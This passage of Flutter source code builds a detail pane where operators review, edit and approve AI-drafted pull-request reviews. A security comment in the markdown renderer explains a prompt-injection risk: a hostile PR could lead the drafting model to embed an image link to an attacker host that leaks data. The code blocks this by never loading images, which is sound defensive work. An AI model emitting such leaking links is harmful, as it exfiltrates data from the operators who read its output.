      _ => (Icons.edit_note, c.warning), // drafted
    };
    final glyph = Icon(icon, size: 18, color: color, semanticLabel: status);
    return Tooltip(
      message: status,
      child: c.statusIcons
          ? Row(mainAxisSize: MainAxisSize.min, children: [
              glyph,
              const SizedBox(width: 4),
              ExcludeSemantics(child: Text(status, style: TextStyle(color: color))),
            ])
          : glyph,
    );
  }
}

/// The detail pane's mode: the rendered read view, a raw-markdown editor, or a
/// live preview of the edit buffer (GitHub-style edit/preview).
enum _DetailMode { view, edit, preview }

/// Which version of the draft the detail pane shows and edits.
enum _Version { full, concise, oneLine }

/// The right detail pane: fetches the selected draft's body (GetReview) and
/// renders it as markdown, with an Edit/Preview toggle (Save → UpdateReview) and
/// a Post review action. Keyed by review_id so selecting a different draft
/// rebuilds it fresh. A `posted`/`approved` draft is locked — editing is
/// disabled and the server would reject a write anyway (UpdateReview → locked).
class _DraftDetail extends StatefulWidget {
  final PortalClients clients;
  final ReviewSummary summary;

  /// History: the draft is shown, never edited, approved or skipped.
  final bool readOnly;
  final VoidCallback onApprove;
  final VoidCallback onSkip;
  const _DraftDetail({
    super.key,
    required this.clients,
    required this.summary,
    this.readOnly = false,
    required this.onApprove,
    required this.onSkip,
    required this.onShortVersions,
  });

  /// Reports the short versions each read of the draft found, so Approve offers
  /// what was just saved.
  final void Function(String reviewId, String condensed, String oneLine)
      onShortVersions;

  @override
  State<_DraftDetail> createState() => _DraftDetailState();
}

class _DraftDetailState extends State<_DraftDetail> {
  final _edit = TextEditingController();
  final _editCondensed = TextEditingController();
  final _editOneLine = TextEditingController();
  String? _body;
  // The short versions as stored, the stale flag, and the body hash a save sends
  // back so it never overwrites someone else's newer body.
  String _condensed = '';
  String _oneLine = '';
  bool _condensedStale = false;
  String _bodySha = '';
  _Version _version = _Version.full;
  bool _truncated = false;
  bool _loading = true;
  bool _saving = false;
  String? _error;
  // The draft is listed but has no readable body on this fleet instance — the
  // server answered NotFound (e.g. it belongs to a different fleet root). A clean
  // empty state, not a connectivity error.
  bool _unavailable = false;
  _DetailMode _mode = _DetailMode.view;

  /// A `posted`/`approved` draft can't be edited (matches the server's write
  /// gate — UpdateReview returns `locked`).
  bool get _locked =>
      widget.readOnly ||
      widget.summary.status == 'posted' ||
      widget.summary.status == 'approved' ||
      widget.summary.status == 'skipped' ||
      !CapabilityScope.of(context).can('write', 'review');

  bool get _bodyDirty => _edit.text != (_body ?? '');
  bool get _condensedDirty => _editCondensed.text != _condensed;
  bool get _oneLineDirty => _editOneLine.text != _oneLine;

  /// An edit buffer differs from what is stored.
  bool get _dirty => _bodyDirty || _condensedDirty || _oneLineDirty;

  @override
  void initState() {
    super.initState();
    _fetch();
  }

  @override
  void dispose() {
    _edit.dispose();
    _editCondensed.dispose();
    _editOneLine.dispose();
    super.dispose();
  }

  void _snack(String msg) {
    if (!mounted) return;
    ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text(msg)));
  }

  Future<void> _fetch() async {
    setState(() {
      _loading = true;
      _error = null;
      _unavailable = false;
    });
    try {
      final reply = await widget.clients.fleet.getReview(
        GetReviewRequest()..reviewId = widget.summary.reviewId,
      );
      if (!mounted) return;
      setState(() {
        _body = reply.body;
        _edit.text = reply.body; // keep the edit buffers in sync with disk
        _condensed = reply.condensedBody;
        _editCondensed.text = reply.condensedBody;
        _oneLine = reply.meta.oneLine;
        _editOneLine.text = reply.meta.oneLine;
        _condensedStale = reply.condensedStale;
        _bodySha = reply.bodySha256;
        _truncated = reply.truncated;
        _loading = false;
      });
      widget.onShortVersions(
          widget.summary.reviewId, reply.condensedBody, reply.meta.oneLine);
    } catch (e) {
      if (!mounted) return;
      // A draft with no readable body here (e.g. one minted under a different
      // fleet root, still listed by ListReviews) comes back as gRPC NotFound —
      // show the empty state, not the offline/retry panel.
      if (_grpcCode(e) == _grpcNotFound) {
        setState(() {
          _unavailable = true;
          _loading = false;
        });
        return;
      }
      setState(() {
        _error = '$e';
        _loading = false;
      });
    }
  }

  Future<void> _save() async {
    setState(() => _saving = true);
    try {
      // The body is always sent; a short version only when it changed (absent
      // leaves it alone). The hash makes a save over a newer body a conflict.
      final req = UpdateReviewRequest()
        ..reviewId = widget.summary.reviewId
        ..body = _edit.text
        ..expectedBodySha256 = _bodySha;
      if (_condensedDirty) req.condensedBody = _editCondensed.text;
      if (_oneLineDirty) req.oneLine = _editOneLine.text;
      final reply = await widget.clients.fleet.updateReview(req);
      switch (reply.status) {
        case 'updated':
          _snack(reply.condensedStale
              ? 'Saved. The concise version may no longer match the full review.'
              : 'Saved.');
          if (!mounted) return;
          setState(() => _mode = _DetailMode.view);
          await _fetch();
        case 'conflict':
          _snack('Someone else changed this draft since you opened it. '
              'Reloaded; your edits were not saved.');
          if (!mounted) return;
          setState(() => _mode = _DetailMode.view);
          await _fetch();
        case 'locked':
          _snack('Locked — this draft is posted/approved and can\'t be edited.');
          await _fetch();
        case 'not_found':
          _snack('Draft not found (superseded?).');
        default:
          _snack('Save: ${reply.status}');
      }
    } catch (e) {
      _snack('Save failed: $e');
    } finally {
      if (mounted) setState(() => _saving = false);
    }
  }

  @override
  Widget build(BuildContext context) {
    final r = widget.summary;
    final posted = r.status == 'posted';
    final skipped = r.status == 'skipped';
    // History offers no actions at all.
    final canAct =
        !widget.readOnly && CapabilityScope.of(context).can('approve', 'review');
    // Approving posts the *persisted* body, so block it while there are unsaved
    // edits — the operator should Save first (edit → save → approve). Also block
    // when there's no readable body here (an unavailable/cross-root draft).
    final canApprove =
        !posted && !skipped && !_dirty && !_saving && !_unavailable;
    return Column(
      crossAxisAlignment: CrossAxisAlignment.stretch,
      children: [
        Padding(
          padding: const EdgeInsets.fromLTRB(16, 12, 16, 8),
          child: Row(
            children: [
              Expanded(
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Text('PR #${r.prNumber} · ${r.repo}',
                        style: Theme.of(context).textTheme.titleLarge),
                    Text(
                      '${r.status} · risk ${r.riskScore.toStringAsFixed(2)}'
                      '${r.gateFailed ? " · gate failed" : ""}'
                      ' · +${r.additions}/-${r.deletions} in ${r.filesChanged} files',
                      style: Theme.of(context).textTheme.bodySmall,
                    ),
                    // When the PR was opened and when it was reviewed, aged from
                    // now; nothing for a draft from before the fields existed.
                    if (reviewTimesLine(r, DateTime.now()) case final times
                        when times.isNotEmpty)
                      Text(
                        times,
                        key: const Key('fleet.detail.times'),
                        maxLines: 2,
                        overflow: TextOverflow.ellipsis,
                        style: Theme.of(context).textTheme.bodySmall,
                      ),
                    // Who asked for and who approved it (security-hardening S19);
                    // a review the poller or Slack started has no requester.
                    if (r.requestedBy.isNotEmpty || r.approvedBy.isNotEmpty)
                      Text(
                        [
                          if (r.requestedBy.isNotEmpty)
                            'requested by ${r.requestedBy.join(", ")}',
                          if (r.approvedBy.isNotEmpty)
                            '${skipped ? "skipped" : "approved"} by ${r.approvedBy}',
                        ].join(' · '),
                        key: const Key('fleet.detail.attribution'),
                        maxLines: 2,
                        overflow: TextOverflow.ellipsis,
                        style: Theme.of(context).textTheme.bodySmall,
                      ),
                  ],
                ),
              ),
              const SizedBox(width: 12),
              // Skip: never post this draft. Not offered once it is posted or
              // already skipped.
              if (canAct && !posted && !skipped) ...[
                OutlinedButton.icon(
                  key: const Key('fleet.detail.skip'),
                  onPressed: _saving ? null : widget.onSkip,
                  icon: const Icon(Icons.block, size: 18),
                  label: const Text('Skip'),
                ),
                const SizedBox(width: 8),
              ],
              if (canAct)
                FilledButton.icon(
                  key: const Key('fleet.detail.approve'),
                  onPressed: canApprove ? widget.onApprove : null,
                  icon: const Icon(Icons.send, size: 18),
                  label: Text(posted
                      ? 'Posted'
                      : skipped
                          ? 'Skipped'
                          : 'Post review'),
                ),
            ],
          ),
        ),
        // Which version: the full review, the concise bullets, the one line.
        if (!_loading && _error == null && !_unavailable)
          Padding(
            padding: const EdgeInsets.fromLTRB(16, 0, 16, 8),
            child: Align(
              alignment: Alignment.centerLeft,
              child: SegmentedButton<_Version>(
                key: const Key('fleet.detail.version'),
                segments: const [
                  ButtonSegment(value: _Version.full, label: Text('Full')),
                  ButtonSegment(value: _Version.concise, label: Text('Concise')),
                  ButtonSegment(value: _Version.oneLine, label: Text('One line')),
                ],
                selected: {_version},
                onSelectionChanged: (v) => setState(() => _version = v.first),
              ),
            ),
          ),
        // Mode toggle + Save. A locked draft has no editor — view only. Hidden
        // when there's no readable body here (an unavailable/cross-root draft).
        if (!_loading && _error == null && !_unavailable)
          Padding(
            padding: const EdgeInsets.fromLTRB(16, 0, 16, 8),
            child: Row(
              children: [
                SegmentedButton<_DetailMode>(
                  key: const Key('fleet.detail.mode'),
                  segments: [
                    const ButtonSegment(
                      value: _DetailMode.view,
                      icon: Icon(Icons.visibility_outlined, size: 18),
                      label: Text('View'),
                    ),
                    ButtonSegment(
                      value: _DetailMode.edit,
                      icon: const Icon(Icons.edit_outlined, size: 18),
                      label: const Text('Edit'),
                      enabled: !_locked,
                    ),
                    ButtonSegment(
                      value: _DetailMode.preview,
                      icon: const Icon(Icons.article_outlined, size: 18),
                      label: const Text('Preview'),
                      enabled: !_locked,
                    ),
                  ],
                  selected: {_mode},
                  onSelectionChanged: (s) => setState(() => _mode = s.first),
                ),
                const Spacer(),
                if (_locked)
                  Text('read-only (${r.status})',
                      style: Theme.of(context).textTheme.bodySmall),
                if (!_locked && _mode != _DetailMode.view) ...[
                  if (_dirty)
                    Padding(
                      padding: const EdgeInsets.only(right: 8),
                      child: Text('unsaved',
                          style: TextStyle(
                              color: Theme.of(context).colorScheme.error)),
                    ),
                  FilledButton.tonalIcon(
                    key: const Key('fleet.detail.save'),
                    // A truncated read would overwrite the full draft (the body is
                    // sent with every save, whichever version is edited).
                    onPressed: (_dirty && !_saving && !_truncated) ? _save : null,
                    icon: _saving
                        ? const SizedBox(
                            width: 16,
                            height: 16,
                            child: CircularProgressIndicator(strokeWidth: 2))
                        : const Icon(Icons.save, size: 18),
                    label: const Text('Save'),
                  ),
                ],
              ],
            ),
          ),
        if (_truncated)
          Container(
            width: double.infinity,
            color: Theme.of(context).colorScheme.errorContainer,
            padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 6),
            child: Text(
                'Body truncated at the server cap — saving would overwrite the '
                'full draft with this shortened copy. Do not save.',
                style: TextStyle(
                    color: Theme.of(context).colorScheme.onErrorContainer)),
          ),
        if (_condensedStale && _version != _Version.full)
          Container(
            key: const Key('fleet.detail.stale'),
            width: double.infinity,
            color: Theme.of(context).colorScheme.tertiaryContainer,
            padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 6),
            child: Text(
                'The full review was edited after this version was made, so it '
                'may no longer match. Check it before posting it.',
                style: TextStyle(
                    color: Theme.of(context).colorScheme.onTertiaryContainer)),
          ),
        const Divider(height: 1),
        Expanded(child: _content()),
      ],
    );
  }

  Widget _content() {
    if (_loading) return const Center(child: CircularProgressIndicator());
    if (_error != null) {
      return _OfflineRetry(
          key: const Key('fleet.detail.retry'),
          message: _error!,
          onRetry: _fetch);
    }
    if (_unavailable) {
      return const Center(
        child: Padding(
          padding: EdgeInsets.all(24),
          child: Text(
            'No stored body for this draft on this fleet instance.\n'
            'It may belong to a different fleet root (an earlier run).',
            textAlign: TextAlign.center,
          ),
        ),
      );
    }
    switch (_mode) {
      case _DetailMode.edit:
        return Padding(
          padding: const EdgeInsets.all(16),
          child: switch (_version) {
            _Version.full => _editor(
                const Key('fleet.detail.editor'), _edit, 'Draft markdown…'),
            _Version.concise => _editor(const Key('fleet.detail.editor.concise'),
                _editCondensed, '- One bullet per line…'),
            _Version.oneLine => Align(
                alignment: Alignment.topLeft,
                child: TextField(
                  key: const Key('fleet.detail.editor.one_line'),
                  controller: _editOneLine,
                  // One line, at most 280 characters as the agent counts them
                  // (Unicode scalar values, not grapheme clusters).
                  inputFormatters: [
                    FilteringTextInputFormatter.deny(RegExp(r'[\r\n]')),
                    const TextInputFormatter.withFunction(capRunes),
                  ],
                  decoration: const InputDecoration(
                    border: OutlineInputBorder(),
                    hintText: 'The verdict and the main push-back…',
                  ),
                  onChanged: (_) => setState(() {}),
                ),
              ),
          },
        );
      case _DetailMode.preview:
        return switch (_version) {
          _Version.full => _markdown(_edit.text),
          _Version.concise => _markdown(_editCondensed.text),
          _Version.oneLine => _oneLineView(_editOneLine.text),
        };
      case _DetailMode.view:
        return switch (_version) {
          _Version.full => _markdown(_body ?? ''),
          _Version.concise => _condensed.isEmpty
              ? const Center(
                  key: Key('fleet.detail.no_condensed'),
                  child: Text('No concise version for this draft.'))
              : _markdown(_condensed),
          _Version.oneLine => _oneLine.isEmpty
              ? const Center(
                  key: Key('fleet.detail.no_one_line'),
                  child: Text('No one-line version for this draft.'))
              : _oneLineView(_oneLine),
        };
    }
  }

  /// A multi-line markdown editor over [controller].
  Widget _editor(Key key, TextEditingController controller, String hint) =>
      TextField(
        key: key,
        controller: controller,
        maxLines: null,
        expands: true,
        textAlignVertical: TextAlignVertical.top,
        keyboardType: TextInputType.multiline,
        style: SeddonColors.of(context)
            .mono
            .copyWith(fontSize: SeddonColors.of(context).sp(13)),
        decoration: InputDecoration(
          border: const OutlineInputBorder(),
          alignLabelWithHint: true,
          hintText: hint,
        ),
        // Refresh the dirty/Save state as the operator types.
        onChanged: (_) => setState(() {}),
      );

  /// The one-line review, as plain selectable text (it is posted as written).
  Widget _oneLineView(String line) => Padding(
        padding: const EdgeInsets.all(16),
        child: Align(
          alignment: Alignment.topLeft,
          child: SelectableText(line,
              key: const Key('fleet.detail.one_line'),
              style: Theme.of(context).textTheme.titleMedium),
        ),
      );

  Widget _markdown(String body) {
    if (body.isEmpty) {
      return const Center(child: Text('Empty draft body.'));
    }
    // Security: the draft body is model-authored from an untrusted PR (CLAUDE.md
    // — the LLM is prompt-injectable). Never auto-fetch an embedded image: a
    // hostile PR could induce `![x](http://attacker/track.png?leak=…)` in the
    // draft, and rendering it would fire a request from the operator's browser
    // (a tracking pixel / SSRF). Replace every image with an inert placeholder;
    // no network request is ever made, whatever the scheme. Links are already
    // inert (we pass no `onTapLink`, so a tap does nothing).
    return Markdown(
      data: body,
      selectable: true,
      sizedImageBuilder: _inertImage,
    );
  }

  /// A non-fetching stand-in for a markdown image — shows the alt text (or the
  /// raw URI) without loading anything. See the security note at the call site.
  Widget _inertImage(MarkdownImageConfig config) {
    final label = (config.alt != null && config.alt!.isNotEmpty)
        ? config.alt!
        : config.uri.toString();
    return Tooltip(
      message: config.uri.toString(),
      child: Row(
        mainAxisSize: MainAxisSize.min,
        children: [
          const Icon(Icons.image_not_supported_outlined, size: 16),
          const SizedBox(width: 4),
          Flexible(
            child: Text('[image not loaded: $label]',
                style: const TextStyle(fontStyle: FontStyle.italic)),
          ),
        ],
      ),
    );
  }
}

/// gRPC `NotFound` status code. `package:grpc/service_api.dart` (all the portal
/// imports) doesn't export `StatusCode`, so we compare the numeric code.
const int _grpcNotFound = 5;

/// The gRPC status code carried by an error, or null if it isn't a `GrpcError`.
/// `GrpcError` isn't exported by `service_api.dart` either, so read `.code`
/// dynamically rather than catching the type.
int? _grpcCode(Object e) {
  try {
    final code = (e as dynamic).code;
    return code is int ? code : null;
  } catch (_) {
    return null;
  }
}

/// Whole-view offline state with a retry, mirroring the other pages' pattern.
class _OfflineRetry extends StatelessWidget {
  final String message;
  final VoidCallback onRetry;
  const _OfflineRetry(
      {super.key, required this.message, required this.onRetry});

  @override
  Widget build(BuildContext context) {
    return Center(
      child: Column(
        mainAxisSize: MainAxisSize.min,
        children: [
          const Icon(Icons.cloud_off, size: 48),
          const SizedBox(height: 12),
          Padding(
            padding: const EdgeInsets.symmetric(horizontal: 32),
            child: Text('Not connected to the fleet (:50086).\n$message',
                textAlign: TextAlign.center),
          ),
          const SizedBox(height: 12),
          FilledButton(onPressed: onRetry, child: const Text('Retry')),
        ],
      ),
    );
  }
}

extension _FirstOrNull<E> on Iterable<E> {
  E? get firstOrNull {
    final it = iterator;
    return it.moveNext() ? it.current : null;
  }
}
